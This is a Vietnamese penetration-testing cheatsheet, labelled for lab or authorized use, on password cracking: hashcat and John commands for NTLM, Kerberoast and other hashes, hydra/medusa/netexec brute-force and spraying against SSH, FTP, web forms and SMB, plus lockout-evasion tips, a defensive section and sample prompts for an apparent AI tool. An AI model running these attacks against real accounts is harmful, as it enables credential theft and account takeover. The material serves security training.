# 18 — Cheatsheet password & hash (lab / được cấp phép)

## 1. Nhận dạng hash nhanh

```bash
hashid '5f4dcc3b5aa765d61d8327deb882cf99'          # hoặc hash-identifier / python3 hashid.py
echo -n 'password' | md5sum ; echo -n 'password' | sha1sum ; echo -n 'password' | sha256sum
# định dạng hay gặp: bcrypt $2y$/$2b$, sha512crypt $6$, md5crypt $1$, argon2 $argon2id$, phpass $P$, MSSQL 0x0100..., NTLM 32 hex
```

## 2. hashcat — mode hay dùng

| Mode | Loại | Lệnh mẫu |
|---|---|---|
| 0 | MD5 | `hashcat -m 0 -a 0 h.txt rockyou.txt -r best64.rule` |
| 100 | SHA1 | `hashcat -m 100 -a 0 h.txt rockyou.txt` |
| 1000 | NTLM | `hashcat -m 1000 -a 0 ntlm.txt rockyou.txt` |
| 13100 | Kerberoast TGS | `hashcat -m 13100 -a 0 kerb.txt rockyou.txt` |
| 18200 | AS-REP roast | `hashcat -m 18200 -a 0 asrep.txt rockyou.txt` |
| 22000 | WPA-PBKDF2-PMKID+EAPOL | `hashcat -m 22000 -a 0 cap.22000 rockyou.txt` |
| 3200 | bcrypt | `hashcat -m 3200 -a 0 bcrypt.txt rockyou.txt` |
| 5400/7400 | sha1crypt/sha256crypt | `hashcat -m 7400 -a 0 h.txt rockyou.txt` |
| 1800 | sha512crypt ($6$) | `hashcat -m 1800 -a 0 shadow.txt rockyou.txt` |
| 5600 | NetNTLMv2 | `hashcat -m 5600 -a 0 netntlmv2.txt rockyou.txt` |
| 13600 | WinZip | `hashcat -m 13600 -a 0 zip.hash rockyou.txt` |
| 11600 | 7-Zip | `hashcat -m 11600 -a 0 7z.hash rockyou.txt` |
| 16500 | JWT (HS256) | `hashcat -m 16500 -a 0 jwt.txt rockyou.txt` |
| 0 + `-a 3` | Mask | `hashcat -m 1000 -a 3 ntlm.txt ?u?l?l?l?l?d?d?s` |

Cách dùng theo tình huống:

```bash
# 1) Wordlist + rule
hashcat -m 13100 -a 0 kerb.txt /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt \
  -r /usr/share/hashcat/rules/best64.rule -r /usr/share/hashcat/rules/d3ad0ne.rule
# 2) Mask và hybrid
hashcat -m 1000 -a 3 ntlm.txt 'Company?d?d?d?d'                 # Company + 4 số
hashcat -m 1000 -a 6 ntlm.txt rockyou.txt '?d?d'               # dict + 2 số (?d)
# 3) Tấn công theo mốc biết (known plaintext) / positional
hashcat -m 0 -a 0 h.txt words.txt --stdout --increment --increment-min 4 --increment-max 8
# 4) Kernel: -d 1 (GPU0), -D 2; chạy nền: --session=lab --restore
hashcat --session=lab -m 1000 -a 0 ntlm.txt rockyou.txt --status --status-timer=30
```

- Danh sách mode đầy đủ: `hashcat --example-hashes | less`, hoặc `hashcat -h | grep <từ khoá>`.
- **bkcrack** cho zip legacy (ZipCrypto) với known plaintext: `bkcrack -C file.zip -c known.txt -p plain.txt`; `fcrackzip -u -D -p rockyou.txt file.zip`.
- **John the Ripper**: `john --format=raw-md5 --wordlist=rockyou.txt h.txt`; `john --format=krb5tgs kerb.txt`; `unshadow passwd shadow > u.txt && john u.txt`; `john --show --format=... h.txt`.
- **JWT secret**: `hashcat -m 16500 jwt.txt rockyou.txt` hoặc `flask-unsign --unsign --cookie '<cookie>' --wordlist rockyou.txt`.

## 3. Online — hydra / medusa / ncrack / netexec

```bash
# SSH / FTP / HTTP basic / form POST
hydra -L users.txt -P rockyou.txt ssh://10.10.10.5 -t 4 -V -f
hydra -L users.txt -P rockyou.txt 10.10.10.5 ftp -f
hydra -L users.txt -P rockyou.txt 10.10.10.5 http-post-form '/login:user=^USER^&pass=^PASS^:Invalid credentials' -f -t 4
hydra -l admin -P rockyou.txt 10.10.10.5 http-get /admin/ -s 8080 -f
medusa -h 10.10.10.5 -U users.txt -P rockyou.txt -M ssh -t 4 -f
netexec smb 10.10.10.5 -u users.txt -p rockyou.txt --continue-on-success   # lưu ý lockout
```

- **Luôn kiểm tra lockout policy trước** (AD: `net accounts /domain`, `nxc smb <dc> -u user -p pass --pass-pol`); spray 1–2 mật khẩu/giờ với nhiều user thay vì dồn 1 user.
- Form: xem Burp request, thay user/pass bằng `^USER^`/`^PASS^`, chuỗi fail đúng 1 phần duy nhất của response lỗi, thêm `H=Cookie: ...` nếu cần.
- Throttle: `-t 4` (hydra mặc định 16), `-W 3` (chờ giây), tránh `-V` khi log lớn.

## 4. Wordlist & rule (SecLists)

```bash
# /usr/share/seclists (hoặc git clone https://github.com/danielmiessler/SecLists)
ls /usr/share/seclists/Passwords/Leaked-Databases/ | head
# wordlist theo ngữ cảnh: tên công ty, thành phố, năm, mùa
cewl -d 3 -m 6 -w custom.txt https://target.example
# sinh biến thể: hashcat --stdout rockyou.txt -r best64.rule -r d3ad0ne.rule > mutated.txt
# username: /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt, names.txt (first.last, flast...)
```

- Rules hữu ích: `best64`, `OneRuleToRuleThemAll.rule`, `dive.rule`, `rockyou-30000.rule`.
- Các bộ hay dùng: `rockyou.txt`, `Common-Credentials/10-million-password-list-top-1000000.txt`, `darkweb2017-top10000.txt`, `Passwords/Wifi/`, `Passwords/Common-Credentials/`.
- Mask thông minh: `?u?l?l?l?d?d?d?d`, `?u?l?l?l?l?d?d?d?s`, năm `20?d?d` — kết hợp `-a 6`/`-a 7` (dict + mask).

## 5. Bảng lỗi thường gặp

| Lỗi | Nguyên nhân | Xử lý |
|---|---|---|
| `Token length exception` | sai mode / hash sai định dạng | kiểm `hashid`, `hashcat --example-hashes -m N` |
| `No hashes loaded` | file có header/khoảng trắng | tách đúng cột hash (vd `$krb5tgs$...`), strip CRLF |
| `Exhausted` rất nhanh | wordlist nhỏ / mask thiếu vị trí | thêm rule, `--increment`, kiểm độ dài |
| `Out of memory` / `CL_OUT_OF_RESOURCES` | GPU yếu, wordlist lớn + nhiều rule | giảm `-w 1`, `--kernel-accel`, dùng `--stdout` pipe |
| Hydra `connection refused` / `0 valid password` | service chưa lên / form fail string sai | `-V -f -t 1` debug 1 request; kiểm chuỗi fail |
| Tài khoản bị lock | spray quá nhanh, không xem policy | dừng, dùng lockout threshold / 2, chờ reset window |
| bcrypt chậm | cost factor cao | chấp nhận, giảm wordlist/rule, ưu tiên GPU mạnh |

## 6. Phòng thủ

1. Password policy dựa trên độ dài + kiểm tra danh sách rò rỉ (breached-password screening), không bắt xoay vòng tuỳ ý.
2. MFA mọi nơi (ưu tiên WebAuthn/passkey); rate limit + lockout theo rủi ro; CAPTCHA cho form login.
3. Hash mật khẩu: Argon2id / bcrypt cost ≥ 12 / scrypt; không MD5/SHA1 trần; pepper + salt riêng từng user.
4. AD: cấm RC4 (krbtgt AES), tắt preauth yếu? (không — bật preauth mặc định), password policy dài, LAPS cho local admin, bảo vệ ADCS, audit Kerberoast/AS-REP (4768/4769 RC4).
5. Giám sát: nhiều login fail từ cùng IP/user (4625), spray (nhiều user trong thời gian ngắn), `nxc`/hydra signal; block SSH/FTP public.
6. User training: passphrase, password manager; kiểm tra credential rò rỉ (HIBP domain monitoring).
7. Bảo vệ file backup/hash: không để `shadow`/`SAM`/`NTDS.dit` đọc được; encrypt backup; hạn chế `secretsdump` path.

## 7. Prompt mẫu cho GAUGE

```
Mình có file kerb.txt từ lab (Kerberoast) và rockyou.txt.
Viết lệnh hashcat nhận diện mode đúng, chạy best64 + one rule, resume nếu dừng,
kèm lệnh xem tiến độ và thời gian ước tính. Chỉ lệnh.
```

```
Viết script Python kiểm tra hash format (NTLM, $6$, $2y$, $krb5tgs$) từ file,
rồi sinh lệnh hashcat tương ứng mỗi loại, gom kết quả vào cracked.txt.
```
